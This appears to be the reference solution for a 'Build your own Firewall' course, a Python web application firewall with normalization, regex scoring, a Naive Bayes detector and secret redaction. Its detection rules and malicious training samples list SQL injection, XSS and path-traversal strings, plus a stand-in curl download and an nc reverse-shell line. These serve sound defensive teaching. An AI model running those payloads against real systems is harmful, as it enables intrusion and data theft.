"""Reference solution for Build your own Firewall (all 11 stages).

Pure Python standard library only — zero external dependencies.
"""

from __future__ import annotations

import argparse
import html
import http.client
import json
import math
import posixpath
import re
import threading
import time
import urllib.parse
import uuid
from collections import Counter
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any

# Standard RFC 9110 hop-by-hop headers (lowercase) that must never be forwarded blindly.
HOP_BY_HOP_HEADERS = frozenset(
    {
        "connection",
        "keep-alive",
        "proxy-authenticate",
        "proxy-authorization",
        "te",
        "trailers",
        "transfer-encoding",
        "upgrade",
    }
)

MAX_BODY_BYTES = 1024 * 1024  # 1 MiB safety limit for request body inspection
UPSTREAM_TIMEOUT = 5.0

# ---------------------------------------------------------------------------
# Stage 5 — Input Normalization
# ---------------------------------------------------------------------------
_WHITESPACE_RE = re.compile(r"\s+")


def normalize_text(raw: str, max_passes: int = 5) -> str:
    """Decode layered URL/HTML encodings, strip null bytes, normalize slashes & whitespace."""
    if not raw:
        return ""
    s = raw
    for _ in range(max_passes):
        prev = s
        s = urllib.parse.unquote_plus(s)
        s = html.unescape(s)
        if s == prev:
            break
    # Strip null bytes that attackers insert to break keyword matches.
    s = s.replace("\x00", "")
    # Normalize Windows-style backslashes to forward slashes.
    s = s.replace("\\", "/")
    # Collapse repeated whitespace and lowercase for case-insensitive matching.
    s = _WHITESPACE_RE.sub(" ", s).strip().lower()
    return s


def normalize_path(raw_path: str) -> str:
    """Normalize a URL path (decoding encodings, stripping null bytes, resolving dot segments)."""
    decoded = raw_path
    for _ in range(5):
        prev = decoded
        decoded = urllib.parse.unquote(decoded)
        decoded = html.unescape(decoded)
        if decoded == prev:
            break
    decoded = decoded.replace("\x00", "").replace("\\", "/")
    if not decoded.startswith("/"):
        decoded = "/" + decoded
    norm = posixpath.normpath(decoded)
    if not norm.startswith("/"):
        norm = "/" + norm
    return norm.lower()


# ---------------------------------------------------------------------------
# Stage 6 — OWASP-style Additive Anomaly Scoring
# ---------------------------------------------------------------------------
SIGNAL_RULES: list[tuple[str, int, re.Pattern[str]]] = [
    # SQL Injection
    ("sqli-union-select", 5, re.compile(r"\bunion\s+(?:all\s+)?select\b", re.IGNORECASE)),
    (
        "sqli-tautology",
        5,
        re.compile(
            r"(?:'|\")\s*(?:or|and)\s+(?:'|\")?\w+(?:'|\")?\s*=\s*(?:'|\")?\w+"
            r"|\b(?:or|and)\s+(\d+)\s*=\s*\1\b",
            re.IGNORECASE,
        ),
    ),
    (
        "sqli-stacked-query",
        4,
        re.compile(r";\s*(?:drop|delete|insert|update|alter|truncate)\b", re.IGNORECASE),
    ),
    (
        "sqli-comment-bypass",
        3,
        re.compile(r"(?:'|--|/\*)\s*(?:or|and|select|union|drop|sleep|benchmark)\b|'\s*--", re.IGNORECASE),
    ),
    (
        "sqli-time-blind",
        4,
        re.compile(r"\b(?:sleep|benchmark|pg_sleep|waitfor\s+delay)\s*\(", re.IGNORECASE),
    ),
    # Cross-Site Scripting (XSS)
    ("xss-script-tag", 5, re.compile(r"<\s*/?\s*script\b", re.IGNORECASE)),
    (
        "xss-event-handler",
        4,
        re.compile(r"\bon(?:error|load|click|mouseover|focus|submit|change|input)\s*=", re.IGNORECASE),
    ),
    ("xss-js-uri", 4, re.compile(r"\bjavascript\s*:", re.IGNORECASE)),
    (
        "xss-dangerous-tag",
        3,
        re.compile(r"<\s*(?:iframe|svg|object|embed)\b[^>]*>", re.IGNORECASE),
    ),
    # Path Traversal / Local File Inclusion
    ("lfi-dotdot", 4, re.compile(r"\.\./")),
    (
        "lfi-sensitive-file",
        5,
        re.compile(r"(?:/etc/passwd|/etc/shadow|/proc/self/environ|win\.ini|boot\.ini)"),
    ),
    # Command Injection
    (
        "cmdi-shell-chain",
        4,
        re.compile(r"[;&|`]\s*(?:cat|ls|id|whoami|uname|curl|wget|nc|bash|sh|python3?)\b"),
    ),
    ("cmdi-subshell", 4, re.compile(r"\$\([^)]+\)|`[^`]+`")),
    ("cmdi-ifs-bypass", 3, re.compile(r"\$\{ifs\}")),
]


def score_signals(texts: list[str]) -> tuple[int, list[str]]:
    """Score normalized text chunks with additive anomaly rules.

    Each rule triggers at most once per request so repeated words in one payload
    don't arbitrarily inflate the score beyond the rule's configured weight.
    """
    total = 0
    matched: list[str] = []
    seen: set[str] = set()
    for text in texts:
        if not text:
            continue
        for rule_id, weight, pattern in SIGNAL_RULES:
            if rule_id not in seen and pattern.search(text):
                seen.add(rule_id)
                total += weight
                matched.append(rule_id)
    return total, matched


# ---------------------------------------------------------------------------
# Stage 7 — Pure-Python Character N-gram Naive Bayes Classifier
# ---------------------------------------------------------------------------
DEFAULT_BENIGN_SAMPLES = [
    "/products/42",
    "/api/users?page=2&limit=20",
    "/search?q=running+shoes",
    "/blog/how-to-learn-python",
    "/api/orders?status=shipped",
    "/docs/getting-started",
    "/api/profile name=alice smith",
    "/checkout/summary?currency=usd",
    "/api/items?sort=created_at&order=desc",
    "/about-us",
    "/contact message=hello I need help with my invoice",
    "/api/v1/health",
    "/catalog/electronics/laptops",
    "/search?q=best+coffee+shops+near+me",
    "/users/bob/settings?theme=dark",
    "/api/comments text=great article thanks for sharing",
    "/news/2026/release-notes",
    "/api/login username=jane.doe@example.com",
    "/support/faq",
    "/api/feedback rating=5 comment=works smoothly",
    "/images/banner.png",
    "/api/events?from=2026-01-01&to=2026-01-31",
    "/cart/add item_id=108 quantity=2",
    "/api/metrics?service=web",
    "/api/account/password-reset?status=sent",
    "/api/webhooks/delivery payload confirmed",
    "/api/files/download?document=annual_summary",
    "/api/plans?action=select your preferred tier",
    "/api/notifications message=delivery complete",
    "/api/union/members?status=active",
    "/api/settings role=editor theme=light",
    "/api/catalog/items?version=2",
    "/api/users?column=created_at&field=email_hash",
]

DEFAULT_MALICIOUS_SAMPLES = [
    "' or '1'='1' --",
    "union all select username, password from users",
    "1; drop table users; --",
    "' or 1=1 #",
    "admin' and sleep(5)--",
    "benchmark(1000000,md5(1))",
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(document.cookie)>",
    "<svg onload=fetch('http://evil.test')>",
    "javascript:alert(1)",
    "<iframe src='javascript:alert(1)'></iframe>",
    "../../../../etc/passwd",
    "..\\..\\windows\\win.ini",
    "/files/../../../etc/shadow",
    "/proc/self/environ",
    "; cat /etc/passwd",
    "| whoami",
    "$(curl http://evil.test/shell.sh)",
    "`id`",
    "&& nc -e /bin/sh 10.0.0.1 4444",
    "'; waitfor delay '0:0:5'--",
    "1' union select null,table_name from information_schema.tables--",
    "<body onload=alert('xss')>",
    "/api/eval?cmd=uname -a;ls -la",
]


def char_ngrams(text: str, ns: tuple[int, ...] = (3, 4)) -> list[str]:
    cleaned = f" {text} "
    grams: list[str] = []
    for n in ns:
        if len(cleaned) < n:
            continue
        for i in range(len(cleaned) - n + 1):
            grams.append(cleaned[i : i + n])
    return grams


class CharNgramNaiveBayes:
    """Educational pure-Python character n-gram Naive Bayes detector."""

    def __init__(self, benign: list[str] | None = None, malicious: list[str] | None = None):
        self.benign_counts: Counter[str] = Counter()
        self.malicious_counts: Counter[str] = Counter()
        self.total_benign_grams = 0
        self.total_malicious_grams = 0
        self.vocab: set[str] = set()
        self.log_prior_ben = 0.0
        self.log_prior_mal = 0.0
        self.fit(
            benign if benign is not None else DEFAULT_BENIGN_SAMPLES,
            malicious if malicious is not None else DEFAULT_MALICIOUS_SAMPLES,
        )

    def fit(self, benign: list[str], malicious: list[str]) -> None:
        self.benign_counts.clear()
        self.malicious_counts.clear()
        self.vocab.clear()
        for sample in benign:
            norm = normalize_text(sample)
            grams = char_ngrams(norm)
            self.benign_counts.update(grams)
            self.vocab.update(grams)
        for sample in malicious:
            norm = normalize_text(sample)
            grams = char_ngrams(norm)
            self.malicious_counts.update(grams)
            self.vocab.update(grams)
        self.total_benign_grams = sum(self.benign_counts.values())
        self.total_malicious_grams = sum(self.malicious_counts.values())
        total_docs = max(1, len(benign) + len(malicious))
        p_ben = max(1, len(benign)) / total_docs
        p_mal = max(1, len(malicious)) / total_docs
        self.log_prior_ben = math.log(p_ben)
        self.log_prior_mal = math.log(p_mal)

    def predict_proba(self, text: str) -> float:
        norm = normalize_text(text)
        grams = char_ngrams(norm)
        if not grams or not self.vocab:
            return 0.0
        v = len(self.vocab)
        denom_ben = self.total_benign_grams + v
        denom_mal = self.total_malicious_grams + v
        # Only accumulate evidence from n-grams present in our vocabulary so
        # unseen neutral words don't skew probabilities through total-count priors.
        log_odds = self.log_prior_mal - self.log_prior_ben
        seen_vocab_grams = 0
        for g in grams:
            if g not in self.vocab:
                continue
            seen_vocab_grams += 1
            p_mal = (self.malicious_counts[g] + 1.0) / denom_mal
            p_ben = (self.benign_counts[g] + 1.0) / denom_ben
            log_odds += math.log(p_mal / p_ben)
        if seen_vocab_grams == 0:
            return 0.0
        # Dampen log-odds by sqrt of matched n-gram count to curb Naive Bayes
        # overconfidence from overlapping character n-grams.
        scaled = max(-20.0, min(20.0, log_odds / math.sqrt(seen_vocab_grams)))
        return 1.0 / (1.0 + math.exp(-scaled))


# ---------------------------------------------------------------------------
# Stage 10 — Outbound Response Leak Prevention (DLP)
# ---------------------------------------------------------------------------
SECRET_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
    (
        "private_key",
        re.compile(
            r"-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----.*?-----END [A-Z0-9 ]*PRIVATE KEY-----",
            re.DOTALL,
        ),
    ),
    ("aws_access_key", re.compile(r"\bAKIA[0-9A-Z]{16}\b")),
    ("openai_like_key", re.compile(r"\bsk-[A-Za-z0-9_-]{16,}\b")),
    ("github_token", re.compile(r"\bgh[pousr]_[A-Za-z0-9]{20,}\b")),
    (
        "api_key_assignment",
        re.compile(
            r"""(?i)((?:api[_-]?key|secret[_-]?key|auth[_-]?token)\s*["']?\s*[:=]\s*["']?)([A-Za-z0-9_\-/+=]{16,})"""
        ),
    ),
]

STACK_TRACE_PATTERNS: list[re.Pattern[str]] = [
    re.compile(r"Traceback \(most recent call last\):", re.IGNORECASE),
    re.compile(r"(?:^|\n)\s*at\s+[\w.$<>]+\s+\([^)]+:\d+:\d+\)"),
    re.compile(r"Exception in thread \"[^\"]+\""),
]


def is_text_content_type(content_type: str) -> bool:
    if not content_type:
        return True
    ct = content_type.split(";", 1)[0].strip().lower()
    if ct.startswith("text/"):
        return True
    return ct in {
        "application/json",
        "application/xml",
        "application/javascript",
        "application/x-javascript",
        "application/problem+json",
    }


def sanitize_response(status: int, content_type: str, body: bytes, request_id: str) -> tuple[int, bytes, list[str]]:
    """Redact secrets and suppress stack traces in text-like response bodies."""
    if not body or not is_text_content_type(content_type):
        return status, body, []

    text = body.decode("utf-8", errors="replace")
    leaks: list[str] = []

    # Stack traces are suppressed with a safe generic error body.
    if any(p.search(text) for p in STACK_TRACE_PATTERNS):
        leaks.append("stack_trace")
        ct = content_type.split(";", 1)[0].strip().lower()
        if "json" in ct:
            safe_body = json.dumps({"error": "internal_server_error", "request_id": request_id}).encode("utf-8")
        else:
            safe_body = f"Internal Server Error (request_id: {request_id})".encode("utf-8")
        new_status = status if status >= 500 else 500
        return new_status, safe_body, leaks

    # Secrets are redacted in place so valid JSON/HTML structure stays intact.
    redacted = text
    for leak_name, pattern in SECRET_PATTERNS:
        if leak_name == "api_key_assignment":
            if pattern.search(redacted):
                leaks.append(leak_name)
                redacted = pattern.sub(r"\1[REDACTED]", redacted)
        else:
            if pattern.search(redacted):
                leaks.append(leak_name)
                redacted = pattern.sub("[REDACTED]", redacted)

    if leaks:
        return status, redacted.encode("utf-8"), leaks
    return status, body, []


# ---------------------------------------------------------------------------
# Stage 9 — Request Body Extraction
# ---------------------------------------------------------------------------
def _flatten_json(obj: Any, out: list[str], params: dict[str, list[str]], key_prefix: str = "") -> None:
    if isinstance(obj, dict):
        for k, v in obj.items():
            ks = str(k)
            out.append(ks)
            if isinstance(v, (str, int, float, bool)) and v is not None:
                vs = str(v)
                params.setdefault(ks.lower(), []).append(vs)
                out.append(vs)
            else:
                _flatten_json(v, out, params, ks)
    elif isinstance(obj, list):
        for item in obj:
            _flatten_json(item, out, params, key_prefix)
    elif isinstance(obj, (str, int, float, bool)):
        out.append(str(obj))


def extract_body_inspection(content_type: str, body: bytes) -> tuple[list[str], dict[str, list[str]]]:
    """Return (raw_texts_to_inspect, body_params_map)."""
    if not body:
        return [], {}
    ct = (content_type or "").split(";", 1)[0].strip().lower()
    if ct.startswith(("image/", "audio/", "video/")) or ct in {"application/octet-stream", "application/pdf"}:
        return [], {}

    raw_text = body.decode("utf-8", errors="replace")
    texts: list[str] = []
    params: dict[str, list[str]] = {}

    if ct == "application/json" or ct.endswith("+json"):
        try:
            parsed = json.loads(raw_text)
        except json.JSONDecodeError:
            return [raw_text], {}
        _flatten_json(parsed, texts, params)
        return texts, params

    if ct == "application/x-www-form-urlencoded":
        pairs = urllib.parse.parse_qsl(raw_text, keep_blank_values=True)
        for k, v in pairs:
            texts.append(k)
            texts.append(v)
            params.setdefault(k.lower(), []).append(v)
        return texts, params

    return [raw_text], params


# ---------------------------------------------------------------------------
# Audit Logging (thread-safe JSONL)
# ---------------------------------------------------------------------------
class AuditLogger:
    def __init__(self, path: str | None):
        self.path = path
        self._lock = threading.Lock()

    def write(self, entry: dict[str, Any]) -> None:
        if not self.path:
            return
        line = json.dumps(entry, sort_keys=True) + "\n"
        with self._lock:
            with open(self.path, "a", encoding="utf-8") as f:
                f.write(line)


# ---------------------------------------------------------------------------
# Rule Config & Virtual Patch Matching (Stages 4 & 11)
# ---------------------------------------------------------------------------
class FirewallConfig:
    def __init__(
        self,
        upstream_url: str,
        rules_path: str | None,
        log_path: str | None,
        threshold: int,
        mode: str,
    ):
        parsed = urllib.parse.urlparse(upstream_url)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            raise ValueError(f"Invalid upstream URL: {upstream_url!r}")
        self.upstream_scheme = parsed.scheme
        self.upstream_host = parsed.hostname
        self.upstream_port = parsed.port or (443 if parsed.scheme == "https" else 80)
        self.upstream_netloc = parsed.netloc
        self.threshold = threshold
        self.mode = mode
        self.logger = AuditLogger(log_path)

        rules_data: dict[str, Any] = {}
        if rules_path:
            with open(rules_path, "r", encoding="utf-8") as f:
                rules_data = json.load(f)

        self.blocked_paths: list[str] = [normalize_path(p) for p in rules_data.get("blocked_paths", [])]
        self.blocked_patterns: list[str] = [normalize_text(p) for p in rules_data.get("blocked_patterns", [])]
        self.virtual_patches: list[dict[str, Any]] = list(rules_data.get("virtual_patches", []))

        ml_cfg = rules_data.get("ml_training") or {}
        benign = ml_cfg.get("benign") if isinstance(ml_cfg.get("benign"), list) else None
        malicious = ml_cfg.get("malicious") if isinstance(ml_cfg.get("malicious"), list) else None
        self.ml_model = CharNgramNaiveBayes(benign=benign, malicious=malicious)
        self.ml_block_prob = float(rules_data.get("ml_threshold", 0.75))
        self.ml_score_weight = int(rules_data.get("ml_weight", 5))


def path_matches_blocked(norm_path: str, blocked: str) -> bool:
    if blocked == "/":
        return norm_path == "/"
    b = blocked.rstrip("/")
    return norm_path == b or norm_path.startswith(b + "/")


def patch_path_matches(norm_path: str, pattern: str) -> bool:
    norm_pat = normalize_path(pattern.replace("*", "__wildcard__")).replace("__wildcard__", "*")
    if norm_pat.endswith("/*"):
        prefix = norm_pat[:-1]  # keeps trailing '/'
        return norm_path.startswith(prefix)
    return norm_path == norm_pat


def check_virtual_patches(
    patches: list[dict[str, Any]],
    method: str,
    norm_path: str,
    params: dict[str, list[str]],
) -> list[str]:
    """Return list of triggered virtual patch IDs."""
    triggered: list[str] = []
    req_method = method.upper()
    for patch in patches:
        patch_id = str(patch.get("id", "unnamed"))
        p_method = str(patch.get("method", "*")).upper()
        if p_method != "*" and p_method != req_method:
            continue
        p_path = str(patch.get("path", ""))
        if p_path and not patch_path_matches(norm_path, p_path):
            continue
        param_name = patch.get("param")
        if not param_name:
            # Whole-route patch
            triggered.append(f"virtual_patch:{patch_id}")
            continue
        values = params.get(str(param_name).lower())
        if not values:
            if patch.get("required", False):
                triggered.append(f"virtual_patch:{patch_id}")
            continue
        allow_list = patch.get("allow")
        allow_pat = patch.get("allow_pattern")
        deny_pat = patch.get("deny_pattern")
        for raw_val in values:
            norm_val = normalize_text(raw_val)
            if allow_list is not None:
                allowed = {normalize_text(str(x)) for x in allow_list}
                if norm_val not in allowed:
                    triggered.append(f"virtual_patch:{patch_id}")
                    break
            if allow_pat is not None:
                if not re.fullmatch(allow_pat, norm_val, re.IGNORECASE):
                    triggered.append(f"virtual_patch:{patch_id}")
                    break
            if deny_pat is not None:
                if re.search(deny_pat, norm_val, re.IGNORECASE):
                    triggered.append(f"virtual_patch:{patch_id}")
                    break
    return triggered


# ---------------------------------------------------------------------------
# HTTP Reverse Proxy Handler
# ---------------------------------------------------------------------------
def strip_hop_by_hop(headers: list[tuple[str, str]]) -> list[tuple[str, str]]:
    """Remove standard hop-by-hop headers and any header listed in Connection."""
    dynamic_hop: set[str] = set()
    for k, v in headers:
        if k.lower() == "connection":
            for token in v.split(","):
                t = token.strip().lower()
                if t:
                    dynamic_hop.add(t)
    drop = HOP_BY_HOP_HEADERS | dynamic_hop
    return [(k, v) for k, v in headers if k.lower() not in drop]


class FirewallHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    config: FirewallConfig  # attached on server class

    def log_message(self, format: str, *args: Any) -> None:
        # Suppress default noisy stderr request logging.
        pass

    def _send_json(self, status: int, payload: dict[str, Any], extra_headers: dict[str, str] | None = None) -> None:
        body = json.dumps(payload).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        if extra_headers:
            for k, v in extra_headers.items():
                self.send_header(k, v)
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body)

    def _read_body(self) -> bytes | None:
        raw_len = self.headers.get("Content-Length")
        if raw_len is None:
            return b""
        try:
            length = int(raw_len)
        except ValueError:
            return b""
        if length < 0 or length > MAX_BODY_BYTES:
            return None
        if length == 0:
            return b""
        return self.rfile.read(length)

    def _handle_all(self) -> None:
        cfg = self.config
        request_id = uuid.uuid4().hex[:12]
        client_ip = self.client_address[0]
        split = urllib.parse.urlsplit(self.path)
        raw_path = split.path or "/"
        raw_query = split.query or ""

        # Stage 1: Health endpoint handled locally without touching upstream.
        if self.command in ("GET", "HEAD") and raw_path == "/__health":
            self._send_json(200, {"status": "ok"}, {"X-Request-ID": request_id})
            return

        body = self._read_body()
        if body is None:
            self._send_json(413, {"error": "payload_too_large", "request_id": request_id}, {"X-Request-ID": request_id})
            return

        # Stage 5: Normalize path & query string for inspection.
        norm_path = normalize_path(raw_path)
        norm_query = normalize_text(raw_query)

        # Collect query params for virtual patching (Stage 11).
        params: dict[str, list[str]] = {}
        for k, v in urllib.parse.parse_qsl(raw_query, keep_blank_values=True):
            params.setdefault(k.lower(), []).append(v)

        # Stage 9: Inspect request body for text/JSON/form content.
        content_type = self.headers.get("Content-Type", "")
        body_texts, body_params = extract_body_inspection(content_type, body)
        for k, vals in body_params.items():
            params.setdefault(k, []).extend(vals)
        norm_body_texts = [normalize_text(t) for t in body_texts if t]

        inspection_texts = [norm_path, norm_query, *norm_body_texts]
        # Also include raw decoded path+query combined so cross-boundary evasion is caught.
        combined_target = normalize_text(raw_path + ("?" + raw_query if raw_query else ""))
        inspection_texts.append(combined_target)

        # Build decision state.
        matched_rules: list[str] = []
        rule_score = 0
        hard_block = False
        reason = ""

        # Stage 4: Explicit blocked paths & patterns.
        for bp in cfg.blocked_paths:
            if path_matches_blocked(norm_path, bp):
                hard_block = True
                reason = f"blocked_path:{bp}"
                matched_rules.append(reason)
                rule_score += cfg.threshold
                break

        if not hard_block:
            for pat in cfg.blocked_patterns:
                if pat and any(pat in t for t in inspection_texts):
                    hard_block = True
                    reason = f"blocked_pattern:{pat}"
                    matched_rules.append(reason)
                    rule_score += cfg.threshold
                    break

        # Stage 11: Virtual patches.
        patch_hits = check_virtual_patches(cfg.virtual_patches, self.command, norm_path, params)
        if patch_hits:
            hard_block = True
            matched_rules.extend(patch_hits)
            rule_score += cfg.threshold
            if not reason:
                reason = patch_hits[0]

        # Stage 6: Additive anomaly scoring.
        sig_score, sig_rules = score_signals(inspection_texts)
        rule_score += sig_score
        matched_rules.extend(sig_rules)

        # Stage 7: Pure-Python ML detection (score URL target and body values, not JSON keys).
        ml_candidates = [combined_target]
        if norm_query:
            ml_candidates.append(norm_query)
        if body_params:
            for vals in body_params.values():
                for v in vals:
                    nv = normalize_text(v)
                    if len(nv) >= 6:
                        ml_candidates.append(nv)
        else:
            ml_candidates.extend(t for t in norm_body_texts if len(t) >= 6)
        ml_score = max((cfg.ml_model.predict_proba(c) for c in ml_candidates if len(c) >= 6), default=0.0)
        if ml_score >= cfg.ml_block_prob:
            matched_rules.append("ml-suspicious")
            total_score = rule_score + cfg.ml_score_weight
        else:
            total_score = rule_score

        if not reason and matched_rules:
            reason = ",".join(matched_rules)

        would_block = hard_block or total_score >= cfg.threshold

        # Stage 8: Enforce vs Monitor mode.
        if would_block and cfg.mode == "enforce":
            cfg.logger.write(
                {
                    "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                    "request_id": request_id,
                    "action": "block",
                    "would_block": True,
                    "method": self.command,
                    "path": raw_path,
                    "norm_path": norm_path,
                    "client_ip": client_ip,
                    "score": total_score,
                    "ml_score": round(ml_score, 4),
                    "rules": matched_rules,
                    "reason": reason or "anomaly_threshold",
                    "status": 403,
                }
            )
            self._send_json(
                403,
                {"error": "blocked", "reason": reason or "anomaly_threshold", "request_id": request_id},
                {"X-Request-ID": request_id},
            )
            return

        # Stage 2 & 3: Forward request to upstream with cleaned headers & fail-safe handling.
        in_headers = strip_hop_by_hop(list(self.headers.items()))
        fwd_headers: dict[str, str] = {}
        existing_xff = ""
        for k, v in in_headers:
            kl = k.lower()
            if kl == "host":
                continue
            if kl == "x-forwarded-for":
                existing_xff = v
                continue
            fwd_headers[k] = v
        fwd_headers["Host"] = cfg.upstream_netloc
        fwd_headers["X-Forwarded-For"] = f"{existing_xff}, {client_ip}" if existing_xff else client_ip
        if body:
            fwd_headers["Content-Length"] = str(len(body))
        fwd_headers["Connection"] = "close"

        upstream_target = raw_path + ("?" + raw_query if raw_query else "")
        conn = None
        try:
            cls = http.client.HTTPSConnection if cfg.upstream_scheme == "https" else http.client.HTTPConnection
            conn = cls(cfg.upstream_host, cfg.upstream_port, timeout=UPSTREAM_TIMEOUT)
            conn.request(self.command, upstream_target, body=body if body else None, headers=fwd_headers)
            resp = conn.getresponse()
            resp_status = resp.status
            resp_headers = strip_hop_by_hop(resp.getheaders())
            resp_body = resp.read()
        except (OSError, http.client.HTTPException, TimeoutError):
            cfg.logger.write(
                {
                    "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                    "request_id": request_id,
                    "action": "error",
                    "would_block": would_block,
                    "method": self.command,
                    "path": raw_path,
                    "client_ip": client_ip,
                    "score": total_score,
                    "ml_score": round(ml_score, 4),
                    "rules": matched_rules,
                    "reason": "upstream_unavailable",
                    "status": 502,
                }
            )
            self._send_json(502, {"error": "bad_gateway", "request_id": request_id}, {"X-Request-ID": request_id})
            return
        finally:
            if conn is not None:
                try:
                    conn.close()
                except OSError:
                    pass

        # Stage 10: Outbound DLP — redact secrets & suppress stack traces.
        resp_ct = ""
        for k, v in resp_headers:
            if k.lower() == "content-type":
                resp_ct = v
                break
        final_status, final_body, leaks = sanitize_response(resp_status, resp_ct, resp_body, request_id)

        if leaks:
            action = "redact"
        elif would_block:
            action = "monitor"
        else:
            action = "allow"

        cfg.logger.write(
            {
                "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                "request_id": request_id,
                "action": action,
                "would_block": would_block,
                "method": self.command,
                "path": raw_path,
                "norm_path": norm_path,
                "client_ip": client_ip,
                "score": total_score,
                "ml_score": round(ml_score, 4),
                "rules": matched_rules,
                "leaks": leaks,
                "status": final_status,
            }
        )

        # Write response back cleanly with updated Content-Length.
        self.send_response(final_status)
        for k, v in resp_headers:
            if k.lower() in ("content-length", "connection"):
                continue
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(final_body)))
        self.send_header("X-Request-ID", request_id)
        self.send_header("Connection", "close")
        self.end_headers()
        if self.command != "HEAD" and final_body:
            self.wfile.write(final_body)

    do_GET = _handle_all
    do_POST = _handle_all
    do_PUT = _handle_all
    do_PATCH = _handle_all
    do_DELETE = _handle_all
    do_HEAD = _handle_all
    do_OPTIONS = _handle_all


def make_server(config: FirewallConfig, listen_port: int) -> ThreadingHTTPServer:
    class ConfiguredHandler(FirewallHandler):
        pass

    ConfiguredHandler.config = config
    server = ThreadingHTTPServer(("127.0.0.1", listen_port), ConfiguredHandler)
    server.daemon_threads = True
    return server


def main() -> None:
    parser = argparse.ArgumentParser(description="Build your own Firewall (WAF)")
    parser.add_argument("--listen", type=int, default=8080, help="Port to listen on")
    parser.add_argument("--upstream", default="http://127.0.0.1:9000", help="Upstream URL")
    parser.add_argument("--rules", default=None, help="Path to rules JSON file")
    parser.add_argument("--log", default=None, help="Path to JSONL audit log file")
    parser.add_argument("--threshold", type=int, default=5, help="Anomaly score block threshold")
    parser.add_argument("--mode", choices=("enforce", "monitor"), default="enforce")
    args = parser.parse_args()

    config = FirewallConfig(
        upstream_url=args.upstream,
        rules_path=args.rules,
        log_path=args.log,
        threshold=args.threshold,
        mode=args.mode,
    )
    httpd = make_server(config, args.listen)
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        httpd.server_close()


if __name__ == "__main__":
    main()
